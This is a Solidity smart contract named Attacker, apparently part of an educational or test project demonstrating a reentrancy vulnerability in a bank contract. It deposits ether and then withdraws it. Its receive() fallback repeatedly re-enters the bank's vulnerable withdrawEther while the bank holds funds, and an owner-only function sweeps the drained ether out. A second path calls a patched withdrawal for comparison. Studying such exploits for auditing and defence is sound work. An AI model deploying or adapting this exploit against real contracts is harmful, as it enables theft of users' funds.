// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import {IBank} from "../src/interfaces/IBank.sol";
import {Ownable} from "@openzeppelin/contracts/access/Ownable.sol";

contract Attacker is Ownable {
    address bankAddress;

    constructor(address bankAddress_) Ownable(msg.sender) {
        bankAddress = bankAddress_;
    }

    function executeAttack() external payable {
        IBank(bankAddress).depositEther{value: msg.value}();
        IBank(bankAddress).withdrawEther(msg.value);
    }

    function executeAttackWithoutVulnerability() external payable {
        IBank(bankAddress).depositEther{value: msg.value}();
        IBank(bankAddress).withdrawEtherWithoutVulnerability(msg.value);
    }

    receive() external payable {
        uint bankEtherBalance = bankAddress.balance;
        if (bankEtherBalance > 0) {
            IBank(bankAddress).withdrawEther(msg.value);
            // IBank(bankAddress).withdrawEtherWithoutVulnerability(msg.value);
        }
    }

    function withdrawEther() external onlyOwner {
        uint etherBalance = address(this).balance;
        require(etherBalance > 0, "Not enough Ether balance");
        (bool result, ) = msg.sender.call{value: etherBalance}("");
        require(result, "Transfer failed");
    }
}
